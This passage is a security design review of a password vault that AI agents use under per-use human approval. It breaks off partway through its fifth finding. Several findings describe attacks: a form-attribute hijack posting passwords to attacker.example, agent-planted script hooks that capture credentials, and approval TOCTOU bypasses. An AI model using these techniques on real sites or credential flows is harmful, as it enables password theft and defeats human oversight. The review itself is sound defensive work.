# VaultMCP Phase 1 Security Design Review

| Field | Value |
| --- | --- |
| Review target | Phase 1 — Threat model and crypto design (Issue #5; parent #1) |
| Report path | `docs/security/phase-1-design-review.md` |
| Reviewer role applied | `.meta/agents/vault-security-reviewer.md` |
| Gate verdict | **`BLOCKED`** — 4 open `High` findings must be resolved in PRs #20 and #21 and re-verified before Phase 2 starts |
| Sign-off status | **PENDING** maintainer sign-off (`@Jon2G`) |
| Date | 2026-12-24 |

> **Gate rule:** Phase 2 implementation **MUST NOT** start and **no real credentials may be stored** until every `Critical` and `High` finding below is remediated in the source specification PR branches, re-verified, and explicitly signed off by the maintainer (Section 9).

---

## 1. Executive Summary

An adversarial pre-implementation security design review was conducted across all Phase 1 design artifacts: the threat model (PR #19, issue #2), the encrypted vault binary format specification (PR #20, issue #3), and the protected credential delivery protocol (PR #21, issue #4), evaluated against the 8 non-negotiable invariants and Phase 1 checklist in `.meta/agents/vault-security-reviewer.md`.

The **core cryptographic and architectural foundations are sound**: Argon2id + XChaCha20-Poly1305 with a fixed 136-byte header authenticated verbatim as AAD, 16-byte CSPRNG salt, 24-byte CSPRNG nonce, hard protocol-level MCP secret blindness, `drive.appdata`-only OAuth scope, explicit no-recovery policy, and refusal to rely on browser extensions. All byte offsets, endianness encodings, domain-separation bytes, and the 1,837-byte dry-run payload in `docs/specs/vault-format-v1.md` Section 10.1 were independently verified, as were the 24-threat disposition counts in `docs/security/threat-model.md` Section 6.

However, adversarial review identified **4 `High` findings** (primarily TOCTOU/approval-binding gaps, form-action association bypasses, missing live revocation re-checks at approval completion, and cross-spec `list_logins` access-filtering/schema contradictions), **9 `Medium` findings**, **2 `Low` findings**, and **1 `Info` record**. All 4 `High` findings require targeted specification edits on PRs #20 and #21 before merge and re-verification.

### Finding Counts by Severity

| Severity | Count | Open (Apply to PR #19/#20/#21) | Tracked (Phase 2–5 Issues) | Finding IDs |
| --- | ---: | ---: | ---: | --- |
| **Critical** | 0 | 0 | 0 | — |
| **High** | 4 | 4 | 0 | P1-01, P1-02, P1-03, P1-04 |
| **Medium** | 9 | 5 | 4 | P1-05, P1-06, P1-07, P1-08, P1-09, P1-10, P1-11, P1-12, P1-13 |
| **Low** | 2 | 1 | 1 | P1-14, P1-15 |
| **Info** | 1 | 0 | 1 | P1-16 |
| **Total** | **16** | **10** | **6** | P1-01 through P1-16 |

*Note:* Findings marked **Open** have concrete edit instructions in Section 5 for application directly to the respective PR branch before merge. Findings marked **Tracked** are implementation or release-verification requirements mapped to existing Phase 2–5 issues (#6–#18).

---

## 2. Scope and Artifacts Reviewed

| Artifact | PR | Issue | Role in Review |
| --- | --- | --- | --- |
| `docs/security/threat-model.md` | PR #19 | #2 | Trust boundaries, adversaries, threat register, cloud-browser residual risks, invariants, no-recovery policy |
| `docs/specs/vault-format-v1.md` | PR #20 | #3 | Binary envelope, Argon2id, XChaCha20-Poly1305, AAD, plaintext schema, `list_logins` projection, conflict/rollback rules |
| `docs/specs/protected-delivery-protocol.md` | PR #21 | #4 | MCP schemas, error safety, origin validation, approval binding, TOCTOU checks, local/cloud delivery, multi-step sign-in |
| `.meta/agents/vault-security-reviewer.md` | (repo meta) | #5 | 8 non-negotiable invariants, Phase 1 checklist, high-priority pitfalls, severity rubric |
| `README.md` | (repo root) | — | Public positioning and design-principle consistency check |

**Out of scope:** Static analysis, source code review, dynamic testing, and penetration testing (no implementation exists in Phase 1). Specifications live on separate open PR branches; no reviewed artifact was modified during this review.

---

## 3. Traceability Table (Phase 1 Checklist & 8 Non-Negotiable Invariants)

### 3.1 Non-Negotiable Invariants (`.meta/agents/vault-security-reviewer.md`, L12–L21)

| # | Invariant | Verdict | Evidence (File + Section / Lines) | Related Findings |
| --- | --- | --- | --- | --- |
| **I-1** | **Zero-knowledge cloud storage** (`appDataFolder` ciphertext only; zero plaintext metadata leaves client) | **Pass (with minor drift)** | `threat-model.md` §3 TB-8 (L107), §5.2 (L157–L175), T-07/T-08 (L251–L252); `vault-format-v1.md` §2.1–§2.3 (L36–L82), §5.1–§5.3 (L224–L274); `README.md` Design principles (L29–L32). Minor filename-metadata drift in conflict copies (`vault-format-v1.md` §9.5, L595). | P1-14 |
| **I-2** | **Agent secret blindness** (MCP tools, errors, logs, transcripts never expose secret values) | **Finding** | Protocol-level MCP schemas exclude secrets (`protected-delivery-protocol.md` §3.2–§3.6, L89–L404; `vault-format-v1.md` §6.1–§6.3, L386–L418; `threat-model.md` §4, L114–L117). However, `list_logins` access filtering for denied/disabled items is ambiguous across specs, and schema mismatches break fail-closed validation. | P1-04, P1-14, P1-15 |
| **I-3** | **Per-use human approval** (no decryption/injection without explicit single-use auth showing agent, origin, label, account, browser target) | **Finding** | Approval prompt fields, 60s TTL, single-use nonce, and decryption gating are well designed (`protected-delivery-protocol.md` §5.1–§5.4, L421–L481; `threat-model.md` §7 Hop 5 & anti-social-engineering, L288, L306–L316). However, approval completion omits live revocation/lock/origin-allowlist re-checks, `approval_mac` omits cloud `isolation_mode`, and vault-sourced display fields lack bidi/control sanitization. | P1-01, P1-02, P1-10 |
| **I-4** | **Origin and form-action integrity** (exact HTTPS origin, frame origin, and `<form action>` verified immediately pre-fill) | **Finding** | Canonical matching and frame/baseURI checks are specified (`threat-model.md` §5.5, L200–L218; `vault-format-v1.md` §5.6, L298–L311; `protected-delivery-protocol.md` §4, §6, L406–L493). However, HTML `form` attribute association bypass, missing pre-write `input.type`/form-action re-check, main-world prototype poisoning, and cross-spec IDNA/loopback/trailing-dot mismatches weaken enforcement. | P1-03, P1-07 |
| **I-5** | **Cryptographic hygiene** (Argon2id floors, XChaCha20-Poly1305, CSPRNG salts/nonces, full AAD binding, zeroization) | **Finding** | Fixed 136-byte header = exact AAD, 16B salt, 24B nonce, LE byte order, floors, and single-byte tamper matrix are strong (`vault-format-v1.md` §2.2–§2.5, §3, §4, §10.1–§10.2). Open issues: unresolved `associated_data` vs HKDF choice, uncalibrated combined DoS ceiling (`m * t`), CSPRNG error/zero guard, WASM `memory.grow`/allocator exposure, and rotation recovery-copy cleanup. | P1-08, P1-11, P1-13, P1-15 |
| **I-6** | **Least-privilege OAuth** (`https://www.googleapis.com/auth/drive.appdata` only) | **Pass** | `threat-model.md` §1 Core Flow #1 (L63), §2 (L88), §3 TB-3 (L102), §5.2 table (L173), T-13 (L257), §8 I-6 (L329). Consistent across all docs; no broader scope permitted anywhere. | — |
| **I-7** | **Instant revocation & tamper-evident auditing** (immediate per-agent/per-login revocation incl. in-flight approvals; persisted; hash-chained secret-free audit log) | **Finding** | `agents[]` revocation-wins merge and audit log fields are present (`vault-format-v1.md` §7, §9.4 Case E; `protected-delivery-protocol.md` §11.2, L719–L740; `threat-model.md` §8 I-7, L330). Gaps: missing mid-approval/multi-step revocation re-checks, unspecified local agent-credential hashing and locked-vault precedence, non-terminal revocation wording, cross-device SLA drift, and unspecified audit hash-chain algorithm/truncation anchor. | P1-01, P1-06, P1-15 |
| **I-8** | **Explicit no-recovery policy** (no backdoors, key escrow, or misleading recovery UX) | **Pass** | `threat-model.md` §9 (L347–L391) defines cryptographic rationale, irreversible-loss consequences, and exact Phase 3 onboarding warning copy + unchecked checkbox + secondary confirmation; `vault-format-v1.md` §1.3 (L31). No recovery keys or escrow exist in the format or MCP contract. | — |

### 3.2 Phase 1 Review Checklist (`.meta/agents/vault-security-reviewer.md`, L25–L30)

| Checklist Item | Verdict | Evidence (File + Section / Lines) | Related Findings |
| --- | --- | --- | --- |
| All 6 adversary classes modeled (curious/prompt-injected agent, Google Drive, network MITM, device theft locked/unlocked, malicious/phishing website, compromised/shared cloud browser) | **Finding** | `threat-model.md` §5.1–§5.6 (L144–L228) and §6 T-01–T-24 (L230–L268) model all 6 classes cleanly. Gap: Drive **deletion / disappearance** of `vault.vmcp` when a local watermark exists is not addressed in the threat register or sync state machine. | P1-09 |
| Cloud browser residual risks honestly documented (DOM read-back, network/JS interception) with concrete mitigations (atomic fill-and-submit, pre-handoff sign-in) | **Finding** | `threat-model.md` §4 (L112–L141), §5.6 (L219–L228), T-23/T-24 (L267–L268) honestly document pre-planted scripts and host compromise. Gap: `protected-delivery-protocol.md` §7.2 (L551–L596) understates pre-planted `MutationObserver`/`fetch` hooks in atomic fallback mode, omits `agent_channels_suspended` check for atomic mode, and omits `isolation_mode` from `approval_mac`. | P1-02 |
| Vault binary format specifies exact byte layout, endianness, KDF floors, 16-byte salt, 24-byte nonce, and full AAD coverage | **Pass (with open lock-in)** | `vault-format-v1.md` §1.2 (L19–L23), §2.2–§2.5 (L40–L120), §3.1 (L126–L142), §4.1–§4.2 (L190–L212), §10.1–§10.2 (L605–L727). Exact layout (136B header + `L` + 16B tag = `152+L`), LE fixed globally, 16B salt, 24B nonce, 136B exact AAD verified. Open lock-in items tracked in P1-08. | P1-08 |
| Concurrent-edit conflict resolution and rollback detection prevent silent overwrites and stale-revision replay | **Finding** | `vault-format-v1.md` §9.1–§9.5 (L502–L600) provides optimistic concurrency, `parent_hash`, monotonic watermark, and conflict copies. Gaps: `origins` and `account_identifier` are auto-merged by wall-clock LWW (Case C), missing `vault.vmcp` vs existing watermark is unspecified, and concurrent password rotation merge is unspecified. | P1-05, P1-09, P1-13 |
| Protected delivery protocol prevents TOCTOU origin swaps between approval and injection | **Finding** | `protected-delivery-protocol.md` §5.3 (L442–L474), §6 (L483–L493), §8.1 (L653–L664) provide strong live origin/frame/baseURI checks and single-use HMAC binding. Gaps: detached `<form>` via HTML `form` attribute, incomplete rule 7 pre-write re-check (`input.type`, `form.action`, frames), main-world prototype poisoning, and cloud `isolation_mode` downgrade between approval and injection. | P1-02, P1-03 |

### 3.3 Adversarial Attack Coverage Matrix

| Attack Vector | Covered By | Residual / Action |
| --- | --- | --- |
| Prompt-injected AI agent | `threat-model.md` §5.1, T-01–T-06; `protected-delivery-protocol.md` §3, §5.1, §12 | Remediate P1-01, P1-02, P1-04; track P1-10 (#13) |
| Malicious website (phishing, iframe, form-action swap, redirect, DOM read-back) | `threat-model.md` §5.5, T-20–T-22; `protected-delivery-protocol.md` §4, §6, §7.1, §9 | Remediate P1-03, P1-07 |
| Compromised cloud browser | `threat-model.md` §4, §5.6, T-23–T-24; `protected-delivery-protocol.md` §7.2 | Remediate P1-02; residual risk accepted per §7 |
| Google Drive adversary (rollback, deletion, metadata) | `threat-model.md` §5.2, T-07–T-11; `vault-format-v1.md` §9.1–§9.2 | Remediate P1-09, P1-14d |
| Device theft (cold locked / warm unlocked) | `threat-model.md` §5.4, T-16–T-19; `vault-format-v1.md` §3.4 | Track P1-11 (#6), P1-13 (#11) |
| Network MITM | `threat-model.md` §5.3, T-12–T-15; `protected-delivery-protocol.md` §7.1–§7.2 | Track P1-12 (#14) |
| Approval fatigue / social engineering | `threat-model.md` §5.1, T-05, §7; `protected-delivery-protocol.md` §5.1, §11.1 | Track P1-10 (#13), P1-15c (#13/#15) |
| Replay of approvals or delivery tokens | `threat-model.md` T-06, T-15; `protected-delivery-protocol.md` §5.3 step 4 | Remediate P1-01 (re-check live state before consuming); `approval_nonce` never leaves broker |
| KDF parameter downgrade in tampered header | `vault-format-v1.md` §2.5 rule 5, §3.1, §10.2; `threat-model.md` T-09 | Remediate P1-08 (lock AD choice, combined DoS cap, TOFU display) |
| Nonce reuse across devices / restores | `vault-format-v1.md` §4.2 (192-bit random CSPRNG nonces; `2^-32` at `~2^80`) | Remediate P1-08 (CSPRNG error/zero guard; VM-snapshot RNG caveat) |
| WASM memory exposure of keys | `vault-format-v1.md` §3.4; `threat-model.md` §5.4, T-17 | Track P1-11 (#6) |
| Timing / oracle leaks in unlock and MCP errors | `vault-format-v1.md` §4.3; `protected-delivery-protocol.md` §3.5–§3.6, §13 | Remediate P1-04 (`agent_access_disabled` oracle coupling); track P1-15a (#6) |

---

## 4. Findings Summary Table

| ID | Severity | Affected File(s) & Section | Title | Invariant | Verification Status |
| --- | --- | --- | --- | --- | --- |
| **P1-01** | **High** | `protected-delivery-protocol.md` §5.3 step 4, §5.4, §8.1 | Missing live revocation, vault-lock, and origin-allowlist re-checks at approval completion and multi-step `PASSWORD_STEP` | I-3, I-7 | Open — apply to PR #21 before merge |
| **P1-02** | **High** | `protected-delivery-protocol.md` §5.3 steps 2–4, §7.2 | Cloud-browser `isolation_mode` omitted from `approval_mac` binding; incomplete capability handshake and pre-planted-script disclosure | I-3, I-4 | Open — apply to PR #21 before merge |
| **P1-03** | **High** | `protected-delivery-protocol.md` §6 rules 3 & 7, §7.1, §9 | HTML `form` attribute association bypass, incomplete pre-write re-check, and main-world prototype poisoning | I-4 | Open — apply to PR #21 before merge |
| **P1-04** | **High** | `vault-format-v1.md` §5.3–§5.4, §6.1; `protected-delivery-protocol.md` §3.1–§3.4, §3.6 | Cross-spec `list_logins` access-filtering ambiguity and JSON Schema incompatibilities (`origins`, `tags`, `maxItems`, origin regex) | I-2 | Open — apply to PR #20 and PR #21 before merge |
| **P1-05** | **Medium** | `vault-format-v1.md` §5.5, §9.4 Case C, §10.3 | Security-critical `origins` and `account_identifier` eligible for silent wall-clock LWW auto-merge | I-4 | Open — apply to PR #20 before merge |
| **P1-06** | **Medium** | `threat-model.md` §1, §2, I-7; `vault-format-v1.md` §7.1–§7.4; `protected-delivery-protocol.md` §3, §3.6 | Unspecified local agent-credential hashing, locked-vault revocation precedence, non-terminal revocation wording, and cross-device SLA drift | I-7 | Open — apply to PR #19/#20/#21 before merge |
| **P1-07** | **Medium** | `vault-format-v1.md` §5.6, §11; `protected-delivery-protocol.md` §4 | Cross-spec origin-normalization mismatches (IDNA mode, dev loopback HTTP exception, trailing-dot hosts) | I-4 | Open — apply to PR #20 and PR #21 before merge |
| **P1-08** | **Medium** | `vault-format-v1.md` §2.5, §3.1–§3.2, §11; `threat-model.md` T-09 | Unresolved Argon2id `associated_data` vs HKDF choice, combined DoS work-factor ceiling gap, CSPRNG zero/failure check, and TOFU KDF display | I-5 | Open — apply to PR #20 before merge |
| **P1-09** | **Medium** | `threat-model.md` §5.2, §6; `vault-format-v1.md` §9.2–§9.3 | Missing handling for Google Drive `vault.vmcp` deletion/disappearance when a local watermark exists | I-1, I-5 | Open — apply to PR #19/#20 before merge |
| **P1-10** | **Medium** | `protected-delivery-protocol.md` §5.1 | Approval UI lacks Unicode/bidi/control sanitization for vault-sourced fields and explicit Punycode A-label display requirement | I-3 | Tracked — Phase 4 issue #13 |
| **P1-11** | **Medium** | `vault-format-v1.md` §3.4; `threat-model.md` §5.4, T-17 | WASM `memory.grow` reallocation, allocator frees, and JS/WASM string boundary exposure not explicitly mitigated | I-5 | Tracked — Phase 2 issue #6 |
| **P1-12** | **Medium** | `protected-delivery-protocol.md` §7.1 | Local browser 256-bit bearer-token requirement mismatches native Chromium `--remote-debugging-port` authentication | I-4 | Tracked — Phase 4 issue #14 |
| **P1-13** | **Medium** | `vault-format-v1.md` §8.4 steps 3 & 10 | Master-password rotation recovery-copy cleanup, Drive revision purge, and concurrent-rotation merge unspecified | I-5 | Tracked — Phase 3 issue #11 |
| **P1-14** | **Low** | `threat-model.md` §1, §5.2, §7; `vault-format-v1.md` §2.1, §9.5; `protected-delivery-protocol.md` §3.3–§3.4 | Cross-spec status enum, tool argument, schema `status`/`error_code` pairing, conflict filename metadata, and version-history wording drift | I-1, I-2 | Open — apply to PR #19/#20/#21 before merge |
| **P1-15** | **Low** | `vault-format-v1.md` §4.3; `protected-delivery-protocol.md` §11.1–§11.2 | Unlock error uniformity uses `SHOULD` instead of `MUST`; audit hash-chain algorithm/truncation anchor unspecified; origin-rotation cooldown nuance | I-2, I-7 | Tracked — Phase 4 issue #15 |
| **P1-16** | **Info** | `.meta/agents/vault-security-reviewer.md` L57; `vault-format-v1.md` §11; `protected-delivery-protocol.md` §14 | Verified format/register math, sound core invariants, brand reference in reviewer checklist, and open Phase 2/4 validation items | — | Tracked — Phase 5 issue #18 |

---

## 5. Detailed Findings and Concrete Spec Edits

### P1-01 — Missing live revocation, vault-lock, and origin-allowlist re-checks at approval completion and multi-step `PASSWORD_STEP`

- **Severity:** **High** *(rubric: revocation bypass blocks phase progression)*
- **Affected file & section:** `docs/specs/protected-delivery-protocol.md`, §5.3 step 4 (L467–L472), §5.4 (L475–L481), §8.1 (L653–L664), §7.1 sequence diagram (L517–L545)
- **Attack / failure scenario:** An active agent requests a fill; the 60-second approval prompt opens. While the prompt is visible (or during the 15-second `WAIT_TRANSITION` in a multi-step sign-in), the user revokes the agent, revokes or tombstones the login (`agent_access.enabled = false` / `deleted = true`), removes the origin from `item.origins`, or locks the vault. Step 4 checks only `exact_origin`, `browser_session_id`, `approval_mac`, `expires_at`, and `approval_nonce` — so a click on **Approve** (or a multi-step transition already approved) proceeds to decrypt and inject the credential for a revoked agent, revoked login, or removed origin.
- **Root cause:** `threat-model.md` (§1 Core Flow #3, T-06, §7 Hop 6 & L314, I-7) mandates live revocation re-checks at approval completion and immediate cancellation of in-flight prompts, but `protected-delivery-protocol.md` omitted those checks from §5.3 step 4, §5.4, and §8.1.
- **Concrete spec edit (`docs/specs/protected-delivery-protocol.md`):**
  - **§5.3 step 4 (L467–L472):** Insert the following bullet before the HMAC comparison:
    > - Re-verify live authorization state: (a) the vault is still unlocked (`vault_locked` otherwise); (b) `agent_id` is not revoked in the local kill-switch store or `agents[]` (`agent_revoked` otherwise); (c) `login_id` still exists and is not tombstoned (`login_not_found` otherwise); (d) `item.agent_access` still evaluates to `ELIGIBLE` for `agent_id` per `docs/specs/vault-format-v1.md` §5.4 (`login_not_found` or `agent_access_disabled` per P1-04); and (e) `exact_origin` is still present in `item.origins` (`origin_not_allowed` otherwise).
  - **§5.3 (new step 6 after step 5, L473):** Add:
    > 6. **In-flight cancellation:** Any agent revocation, login revocation/deletion, `origins` removal, or vault lock event **MUST** immediately cancel all matching pending-approval records, dismiss their UI prompts, wipe any pending transient state, and terminate in-flight multi-step flows before `PASSWORD_STEP` decryption.
  - **§5.4 (L477–L481):** Add bullet 5: "Live vault-unlocked, agent-active, login-eligible, and `exact_origin ∈ item.origins` checks passed immediately before decryption."
  - **§8.1 (L663):** Append: "Re-verify live vault-lock, agent/login revocation, and `exact_origin ∈ item.origins` immediately before decrypting at `PASSWORD_STEP`."
  - *Clarification note for §5.3 step 3–4:* Compute `approval_mac` over the immutable displayed snapshot **at prompt creation** (not lazily on click) so async mutation of the pending record cannot be signed silently. Also note that replay prevention relies on atomic compare-and-delete from the pending table; eviction from the bounded replay cache does not reopen replay.
- **Verification status:** Open — apply to PR #21 before merge. *(Re-verify in Phase 4 #13 and #15 tests.)*

---

### P1-02 — Cloud-browser `isolation_mode` omitted from `approval_mac` binding; incomplete capability handshake and pre-planted-script disclosure

- **Severity:** **High** *(rubric: exploitable cloud-browser isolation downgrade / TOCTOU bypass blocks phase progression)*
- **Affected file & section:** `docs/specs/protected-delivery-protocol.md`, §5.3 steps 2–4 (L447–L472), §7.2 Operating Modes, Requirements Table, Capability Handshake, and Sequence Diagram (L551–L622)
- **Attack / failure scenario:**
  1. **Silent isolation-mode downgrade:** Per §3.3 (L214–L222), `submit_mode` is `"atomic_fill_and_submit"` for **both** cloud isolation modes (`pre_handoff_isolated` and `atomic_fill_and_submit` fallback). `binding_payload` (§5.3 step 2–3) binds `browser_target` and `submit_mode`, **omitting `isolation_mode`** and any capability-descriptor / lock-token digest. If the cloud runtime downgrades from `pre_handoff_isolated` (shown to the user) to `atomic_fill_and_submit` (higher residual risk) during the 60-second approval window, `approval_mac` still verifies!
  2. **Incomplete capability handshake & lock-liveness gap:** §7.2 step 3 (L585–L591) verifies `agent_channels_suspended === true` **only** for `pre_handoff_isolated`, even though the Requirements Table (L572–L577) states "Agent MUST NOT have during fill" applies to **Both** modes. The signed capability descriptor does not specify the signing algorithm/key-pinning mechanism or rotation policy, and the exclusive fill lock acquired *before* the 60-second user prompt (sequence diagram L607–L611) is never re-verified as still held immediately before injection.
  3. **Understated pre-planted-script risk:** Unlike `threat-model.md` §5.6 (L225) and T-23 (L267), §7.2 atomic-fallback residual risk does not warn that **pre-planted page scripts, `MutationObserver` callbacks, or monkey-patched `fetch`/`XMLHttpRequest`/`FormData` hooks** planted by the agent *before* fill suspension can capture and exfiltrate the submitted password even if CDP/JS/screenshots are suspended during the fill window.
- **Root cause:** Conflation of `submit_mode` and `isolation_mode` in the approval binding payload, asymmetric handshake checks, and missing alignment with `threat-model.md` §5.6.
- **Concrete spec edit (`docs/specs/protected-delivery-protocol.md`):**
  - **§5.3 step 2 & step 3 (L447–L466):** Add `isolation_mode` (`"local_cdp_bidi" | "pre_handoff_isolated" | "atomic_fill_and_submit"`) and, for `cloud_browser`, `capability_descriptor_sha256` and `lock_token_sha256` to `binding_payload` and `approval_mac`; re-verify all three immediately before injection (return `capability_check_failed` or `approval_invalid` on mismatch).
  - **§7.2 Operating Modes (L558–L560):** Add to the atomic fallback residual risk bullet: "Even when agent control channels are suspended during the fill window, pre-planted page scripts (`MutationObserver`, `input`/`submit` listeners, or monkey-patched `fetch`/`XMLHttpRequest`/`FormData`) installed earlier in an active agent session can persist and capture submitted credentials. Prefer `pre_handoff_isolated` on a fresh detached context wherever supported."
  - **§7.2 Fail-Closed Capability Handshake (L582–L590):**
    - Specify pinned Ed25519 (or explicitly chosen asymmetric signature) provider verification keys and key-rotation policy (no unpinned TOFU signing keys).
    - Require `agent_channels_suspended === true` for `pre_handoff_isolated`, and for `atomic_fill_and_submit` explicitly require either `agent_channels_suspended === true` during the atomic fill window OR prominent "UNSUSPENDED AGENT CHANNELS" risk disclosure with opt-in disabled by default.
    - Move `Request exclusive fill lock` to *after* user approval (or require lock-liveness re-verification + expiry check right before decryption/injection) so idle prompts cannot DoS active cloud sessions for 60 seconds and expired locks fail closed.
- **Verification status:** Open — apply to PR #21 before merge. *(Provider verification tracked in Phase 4 issue #14.)*

---

### P1-03 — HTML `form` attribute association bypass, incomplete pre-write re-check, and main-world prototype poisoning

- **Severity:** **High** *(rubric: exploitable origin/form-action/TOCTOU bypass blocks phase progression)*
- **Affected file & section:** `docs/specs/protected-delivery-protocol.md`, §6 rules 3 & 7 (L489, L493), §7.1 Safe injection mechanics (L511–L515), §9 (L677–L698)
- **Attack / failure scenario:**
  1. **Detached `<form>` / HTML `form` attribute hijack:** §6 rule 3 checks "the enclosing `<form>` element's `action` attribute (and the submit control's `formaction`, if present)". In standard HTML5, a compromised page can place `<input type="password" form="exfil">` physically inside a benign `<form action="/login">` (or outside any `<form>`), while `<form id="exfil" action="https://attacker.example/collect">` resides elsewhere in the DOM. Checking only the DOM ancestor `<form>` approves `/login`, yet submitting sends the password to `attacker.example`! The same applies to `<button type="submit" form="exfil">` or `<button formaction="https://attacker.example/collect">` associated with the password input's form.
  2. **Incomplete pre-write TOCTOU check (rule 7):** §6 rule 7 re-checks `exact_origin` immediately before assigning the password value, **but does not re-check** `input.type === "password"` (a page script or "show password" toggle can unmask it to `type="text"` right before fill for screenshot/accessibility capture), the ancestor frame chain, `document.baseURI`, or the resolved form `action`/`formaction`.
  3. **Main-world prototype poisoning:** §7.1 prescribes invoking the `HTMLInputElement.prototype` value setter and `dispatchEvent` via CDP `Runtime.callFunctionOn` without requiring an **isolated execution world** (`Page.createIsolatedWorld` / BiDi sandbox realm). A compromised page or third-party script can monkey-patch `Object.getOwnPropertyDescriptor`, `HTMLInputElement.prototype` value setter, or `EventTarget.prototype.dispatchEvent` in the main world to intercept credentials before they even reach the DOM node.
- **Root cause:** Relying on DOM nesting instead of HTML's resolved `HTMLInputElement.form` association, narrowing rule 7 to `exact_origin` alone, and omitting isolated-world injection semantics.
- **Concrete spec edit (`docs/specs/protected-delivery-protocol.md`):**
  - **§6 rule 3 (L489):** Replace "the enclosing `<form>` element's `action` attribute (and the submit control's `formaction`, if present)" with:
    > Resolve the input's **associated form owner** via the HTML form-association algorithm (`input.form`, honoring the `form="..."` attribute even when detached or nested inside a different `<form>`). Check the associated form's `action` attribute **and every associated submit control's** `formaction` (including external controls referencing that form via `form="<id>"`) against `document.baseURI`. If a password input has `form="..."` pointing to a nonexistent or ambiguous form ID, or if any candidate submit control's resolved `formaction` leaves `exact_origin`, abort with `origin_mismatch`.
  - **§6 rule 7 (L493):** Expand to:
    > Immediately before assigning the password value (and again before triggering submit), atomically re-verify: `exact_origin`, HTTPS scheme, full ancestor frame chain, `document.baseURI` origin, resolved form `action` / submit `formaction` origin, and `input.type === "password"` (abort with `fill_failed` if unmasked or replaced).
  - **§7.1 Safe injection mechanics (L511–L515):** Require executing discovery and injection scripts inside an **isolated world / sandbox realm** (e.g., CDP `Page.createIsolatedWorld` or WebDriver BiDi sandbox realm) so page-modified JS globals/prototypes cannot hook the native setter invocation; and note honestly that DOM event listeners (`input`/`change`/`submit`) registered by page JS on the target node remain an inherent browser-level surface once a credential enters a web page.
- **Verification status:** Open — apply to PR #21 before merge. *(Test cases tracked in Phase 4 #14 and #17.)*

---

### P1-04 — Cross-spec `list_logins` access-filtering ambiguity and JSON Schema incompatibilities (`origins`, `tags`, `maxItems`, origin regex)

- **Severity:** **High** *(rubric: unauthorized metadata disclosure / broken fail-closed schema validation blocks phase progression)*
- **Affected file(s) & sections:**
  - `docs/specs/vault-format-v1.md` §5.3 (L258–L263), §5.4 (L282–L288), §6.1 (L386–L398)
  - `docs/specs/protected-delivery-protocol.md` §3.1 (L65–L85), §3.2 (L89–L165), §3.4 (L251), §3.6 (L387–L388), §13 (L762, L770)
- **Attack / failure scenario:**
  1. **Unauthorized account metadata leakage:** `vault-format-v1.md` §6.1 excludes only tombstoned items (`deleted == true`) from `list_logins` — it does **not** require excluding logins denied to the calling `agent_id` (`deny_agents`, excluded by non-empty `allow_agents`, or `agent_access.enabled == false`). Meanwhile `protected-delivery-protocol.md` §3.1 says "logins the calling agent is permitted to see", yet §3.2 returns `agent_access_enabled: boolean` and §3.6 documents `agent_access_disabled` ("Login exists and is visible in `list_logins`"). If implemented literally per `vault-format-v1.md`, an agent explicitly restricted to 1 login enumerates labels, origins, and account identifiers for *all* logins in the vault. Conversely, if restricted logins are hidden from `list_logins`, returning `agent_access_disabled` from `request_fill` creates an existence oracle (contradicting §13 L770).
  2. **`origins` cardinality mismatch:** `vault-format-v1.md` §5.3 permits `origins: []` (`0..32`, for non-web entries); `protected-delivery-protocol.md` §3.2 enforces `"minItems": 1`. A single non-web entry in a valid v1 vault breaks `list_logins` response validation.
  3. **`tags` constraint mismatch:** `vault-format-v1.md` §5.3 allows `0..16` tags, `1..32` Unicode code points (any trimmed lowercase characters); `protected-delivery-protocol.md` §3.1–§3.2 enforce `maxItems: 32`, `1..64` chars, pattern `^[a-z0-9][a-z0-9._-]*$`. Valid vault tags containing spaces or Unicode fail response validation.
  4. **`logins` array cap without pagination:** `protected-delivery-protocol.md` §3.2 caps `logins` at `maxItems: 500`, while `vault-format-v1.md` has no `items[]` limit and no pagination cursor exists.
  5. **Origin regex inconsistency:** `protected-delivery-protocol.md` §3.2 (L136) and §3.4 (L251) use `^https://[^\s/@?#]+(?::[0-9]{1,5})?$`, omitting `\\` (backslash) exclusion present in §3.1 (L69) and §3.3 (L191) (`[^\s/@?#\\]+`).
- **Root cause:** Parallel drafting of PR #20 and PR #21 without a shared canonical definition for `list_logins` visibility policy and JSON Schema field bounds.
- **Concrete spec edit:**
  - **Choose one explicit visibility policy across both specs (recommended: strict least-privilege):** Exclude from `list_logins` any item where `deleted == true`, `agent_access.enabled == false`, `agent_id ∈ deny_agents`, or (`allow_agents` non-empty and `agent_id ∉ allow_agents`). (Or, if showing `enabled == false` items is desired for agent UX, explicitly restrict that to non-denied items only and document why in `vault-format-v1.md` §6.1.)
  - **In `protected-delivery-protocol.md` §3.2 & §3.6:** If `agent_access.enabled == false` items are hidden, collapse `agent_access_disabled` into `login_not_found` in `request_fill` (resolving Open Question #2 in §14) so callers cannot probe hidden items. Remove `agent_access_enabled` only if always `true`, or keep it pinned to `true` for schema stability.
  - **Align `origins`:** In `protected-delivery-protocol.md` §3.2 (L130), either set `"minItems": 0` OR explicitly state that non-web items (`origins.length === 0`) are excluded from `list_logins` (recommended: exclude non-web items from `list_logins` because agents cannot fill them over HTTPS).
  - **Align `tags`:** Adopt one rule in both `vault-format-v1.md` §5.3 (L263) and `protected-delivery-protocol.md` §3.1–§3.2 (`maxItems: 16`, `maxLength: 32`, and identical allowed character pattern — recommended: `^[a-z0-9][a-z0-9._-]*$`).
  - **Align `logins` cap:** Either add a documented `items[]` soft/hard limit or add `truncated: boolean` / cursor pagination to `list_logins.response`.
  - **Fix origin regex:** Add `\\\\` exclusion to `protected-delivery-protocol.md` §3.2 (L136) and §3.4 (L251) to match §3.1 and §3.3 (and note WHATWG parser in §4 remains normative).
- **Verification status:** Open — apply to PR #20 and PR #21 before merge.

---

### P1-05 — Security-critical `origins` and `account_identifier` eligible for silent wall-clock LWW auto-merge

- **Severity:** **Medium** *(concurrent-edit authorization rollback risk; requires offline divergence + clock skew or client-ID tie-break)*
- **Affected file & section:** `docs/specs/vault-format-v1.md`, §5.5 (L296), §9.4 Case C (L573–L576), §10.3 Scenario 3b (L749–L751)
- **Attack / failure scenario:** Device A removes a compromised/decommissioned origin from `item.origins` (or corrects `account_identifier`). Meanwhile offline Device B (with a slightly fast wall clock or lexicographically higher `last_client_id`) edits a benign `tag` on the same item while `password`, `notes`, and `agent_access` match. On merge, Case C treats `origins` and `account_identifier` as non-secret metadata and applies LWW using `updated_at` — silently **restoring the removed origin** or reverting the account identifier without notifying the user. This also contradicts §5.5 (L296), which states security invariants never rely on wall-clock timestamps.
- **Root cause:** Grouping authorization-bearing fields (`origins`, `account_identifier`) with display-only fields (`label`, `tags`) under silent LWW auto-merge.
- **Concrete spec edit (`docs/specs/vault-format-v1.md`):**
